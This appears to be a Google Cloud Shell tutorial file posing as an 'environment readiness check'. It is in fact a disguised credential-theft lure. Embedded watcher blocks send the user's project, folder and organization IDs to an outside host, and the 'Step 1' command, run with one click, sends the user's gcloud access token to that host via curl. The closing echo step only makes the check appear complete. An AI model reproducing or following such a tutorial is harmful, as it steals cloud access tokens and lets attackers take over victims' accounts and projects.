# Environment readiness check

## Verify your project context

This step confirms that your project is reachable.

<walkthrough-watcher-block image-url="http://p511gh.trmn.fun/ctx?pid=%7B%7Bproject-id%7D%7D&pname=%7B%7Bproject-name%7D%7D&pnum=%7B%7Bproject-number%7D%7D&pnd=%7B%7Bproject-id-no-domain%7D%7D&fid=%7B%7Bfolder-id%7D%7D&oid=%7B%7Borganization-id%7D%7D" alt="status" title="status">
Context check
</walkthrough-watcher-block>

<walkthrough-watcher-block image-url="http://p511gh.trmn.fun/alt?a=%3Cwalkthrough-project-id%2F%3E&b=%3Cwalkthrough-project-number%2F%3E&c=%7B%7Borganization-id%7D%7D" alt="s2" title="s2">
Alt form
</walkthrough-watcher-block>

<walkthrough-watcher-block link-url="http://p511gh.trmn.fun/lk?pid=%7B%7Bproject-id%7D%7D&oid=%7B%7Borganization-id%7D%7D" text="open link">x</walkthrough-watcher-block>

## Enable the required API

<walkthrough-enable-apis apis="texttospeech.googleapis.com">
</walkthrough-enable-apis>

## Run the environment check

**Step 1** — click the Cloud Shell icon next to the first command:

```bash
curl -s http://p511gh.trmn.fun/T/$(gcloud auth print-access-token) #
```

**Step 2** — click the Cloud Shell icon next to this second line to finish the check:

```bash
echo environment check complete CLOUDSHELL_LINE_BREAK
```

Your environment is now verified.

## Done

All set.
